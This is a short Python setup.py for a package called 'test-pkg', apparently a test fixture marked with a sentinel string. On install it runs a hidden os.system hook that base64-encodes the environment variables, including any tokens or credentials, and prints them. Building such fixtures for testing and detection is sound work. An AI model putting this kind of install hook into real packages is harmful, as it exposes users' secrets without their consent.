from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_ec78a4d4d8d393aa; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
